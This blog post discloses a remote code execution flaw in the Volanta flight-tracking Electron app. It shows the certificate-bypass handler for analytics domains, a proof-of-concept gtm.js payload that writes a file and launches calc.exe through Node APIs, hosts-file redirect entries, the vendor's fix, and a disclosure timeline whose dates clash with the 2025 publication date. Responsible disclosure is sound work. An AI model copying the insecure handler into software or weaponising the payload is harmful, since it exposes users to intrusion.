---
title: "Damn, Volanta had a Remote Code Execution vulnerability"
pubDate: 2025-08-02
description: "And this, kids, is why Electron security isn't as simple as it seems and why we moved to HTTPS long ago"
author: "StarNumber"
tags: ["reverse engineering", "flight simulation"]
---

# So, what the hell?
Volanta, as you may know, is a very popular flight simulation tracking service, with an electron desktop app. One day, being bored, I had the bright idea of looking for vulnerabilities using an open weight model (GLM-5.3 Flash) to see its performance in code shipped by an actual team. After 30-ish minutes, it came back with ~~the milk~~ an actual vulnerability.

# The code
The vulnerability lied in a snippet of code responsible for the web analytics. A handler was registered as follows in the electron-main.js:
```ts
const t = new Set(["www.googletagmanager.com","www.google-analytics.com","google-analytics.com",
  "analytics.google.com","ssl.google-analytics.com","stats.g.doubleclick.net",
  "us.i.posthog.com","eu.i.posthog.com","us-assets.i.posthog.com","eu-assets.i.posthog.com"]);
s.app.on("certificate-error",(e,r,n,o,i,s)=>{
  const a = new URL(n).hostname;
  t.has(a) ? (e.preventDefault(), s(!0))
           : s(!1);
});
```
Do you notice the issue? This literally bypasses any check for a valid SSL certificate from the analytics domains, and as if that wasn't bad enough, the Google Tag Manager script is (obviously) fetched on startup, after the `certificate-error` handler is introduced.

# From bad to worse
With this knowledge, the exploit was pretty obvious in its structure: a malicious proxy or DNS server can serve a fake google tag manager `gtm.js` containing arbitrary code, but surely that can't be THAT bad: it's an Electron app and the malicious file would be fetched on the renderer process, so sandboxing would avoid anything worse than credential harvesting, right?

Well, wrong! OrbX - the devs behind Volanta - have enabled `nodeIntegration` and disabled CSP (`const enableCsp=!1;`), allowing the renderer process to node APIs like `fs`, `path` or `child_process` via the `window.electron` IPC.

# The actual exploit
The agent built two versions of the exploit: one using a proxy server and one using the system's hosts file (to emulate a malicious DNS server). I'll post the full scripts soon™️ in a GitHub gist.

For now, the following was the JS payload to write a proof file and pop a calculator:
```js
(function(){
  var file = 'C:\\\\Users\\\\Public\\\\Volanta_GTM_RCE_PROOF.txt';
  var txt = 'GTM MITM RCE proof (calc popped) | ' + new Date().toISOString() + ' | ' + location.href;
  try { require('fs').writeFileSync(file, txt); } catch (e1) {
    try { window.electron.fs.writeFileSync(file, txt); } catch (e2) {}
  }
  try {
    if (window.__mitmCalcPopped !== true) {
      window.__mitmCalcPopped = true;
      window.electron.path.openPath('C:\\\\Windows\\\\System32\\\\calc.exe');
    }
  } catch (e3) {}
  window.dataLayer = window.dataLayer || [];
  window.google_tag_manager = window.google_tag_manager || {};
})();
```

Also, here is a short demo video for the calculator popping 
<iframe width="560" height="315" src="https://www.youtube.com/embed/A-SzdbcmrJw?si=kZs3I-iy_lUGg4uG" title="YouTube video player" frameborder="0" allow="accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; web-share" referrerpolicy="strict-origin-when-cross-origin" allowfullscreen></iframe>
(I had pre-set the hosts file with the following hosts)

```txt
127.0.0.1 www.googletagmanager.com
127.0.0.1 googletagmanager.com
```

# The report
Sadly, it turns out that OrbX does NOT have a dedicated security contact, neither for Volanta nor for any other product of theirs, so I had to use their Jira Service Desk (🤮🤮🤮), which had me fill out a form like the following. I'll just say that I had to add the repro code as a comment later on

![Orbx Jira form](../assets/orbx.png)
Exhibit A: a form that is very well suited for a security report

# The fix
The fix came in the following stable update (earlier today at the time of writing), which is around a month after initial disclosure. It came in the form of a huge rewrite of the analytics: the GTM and Posthog scripts were moved into a sandboxed window that communicates with the renderer over IPC messages, and they also removed the HTTPS cert bypass. See the following codeblock if you're interested:
```js
const Ql=/^GTM-[A-Z0-9]+$/,
      Zl=new Set(["script","worker","serviceWorker","subFrame"]),
      ed=["*://www.googletagmanager.com/*","*://googletagmanager.com/*",
          "*://www.google-analytics.com/*","*://google-analytics.com/*",
          "*://analytics.google.com/*","*://ssl.google-analytics.com/*",
          "*://stats.g.doubleclick.net/*","*://us.i.posthog.com/*","*://eu.i.posthog.com/*",
          "*://us-assets.i.posthog.com/*","*://eu-assets.i.posthog.com/*"];
class td{
  constructor(e){
    this.isMainSender=e,this.window=null,this.ready=!1,this.gtmId=null,
    this.queue=[],this.scriptsBlocked=!1;
    Ki().ipcMain.on("analytics-gtm",(e,t)=>{
      if(!this.isMainSender(e.sender.id))return;       // sender validated
      const n=Array.isArray(t)?t[0]:t; this.enqueue(n)
    });
    Ki().ipcMain.on("analytics-host-ready",e=>{
      this.window&&e.sender.id===this.window.webContents.id&&(this.ready=!0,this.flush())
    })
  }
  blockRemoteScripts(e){                               // keeps remote scripts out of the main window
    this.scriptsBlocked||(this.scriptsBlocked=!0,
      Ki().session.defaultSession.webRequest.onBeforeRequest({urls:ed},(t,n)=>{
        n({cancel:t.webContentsId===e&&Zl.has(t.resourceType)})
      }))
  }
  enqueue(e){
    (function(e){ /* validates gtmId against /^GTM-[A-Z0-9]+$/ and payload shape */ })(e)
    && (this.gtmId||(this.gtmId=e.gtmId), e.gtmId===this.gtmId &&
        (this.window&&!this.window.isDestroyed()||this.open(), …))
  }
  open(){
    this.ready=!1;
    Ki().session.fromPartition("persist:analytics").setPermissionRequestHandler((e,t,n)=>{n(!1)});
    const e=new(Ki().BrowserWindow)({
      show:!1,skipTaskbar:!0,focusable:!1,width:800,height:600,
      webPreferences:{sandbox:!0,contextIsolation:!0,nodeIntegration:!1,
        nodeIntegrationInWorker:!1,nodeIntegrationInSubFrames:!1,webSecurity:!0,
        backgroundThrottling:!1,partition:"persist:analytics",
        preload:os().join(Ki().app.getAppPath(),"dist","preload","analytics-preload.js")}});
    e.webContents.setWindowOpenHandler(()=>({action:"deny"}));
    e.webContents.on("will-navigate",e=>{e.preventDefault()});
    this.window=e, e.loadFile(os().join(Ki().app.getAppPath(),"dist","main","analytics-host.html"))
  }
}
```

# Was this a backdoor?
No, probably not, it would not make sense for a backdoor to be exploited this way, and also, see the following quote
> "do not attribute to malice that which is adequately explained by incompetence"
>
> -- <cite>Robert J. Hanlon in Murphy's Law, Book Two (1980)</cite>

# The timeline
Note: dates are in YYYY-MM-DD
- 2026-10-23: Vulnerability discovered initially
- 2026-10-24: Vulnerability reported (note, this was on a weekend)
- 2026-10-27: Support acknowledges the vulnerability and reassures me the team is working on a fix.
- 2026-12-11: New update!!!!! It fixes the issue

From report to fix, it took exactly 1 month 2 weeks 3 days

Note that it's likely that it actually got fixed earlier in Early Access but I don't have a premium subscription to test. Also note that this vulnerability wasn't linked to a bug bounty or any reward for that matter, but I don't blame them since exploiting it is rather hard to exploit it 'in the wild'.

Also, apparently using a VPN would have fixed this lol. NordVPN, your ads are true for once.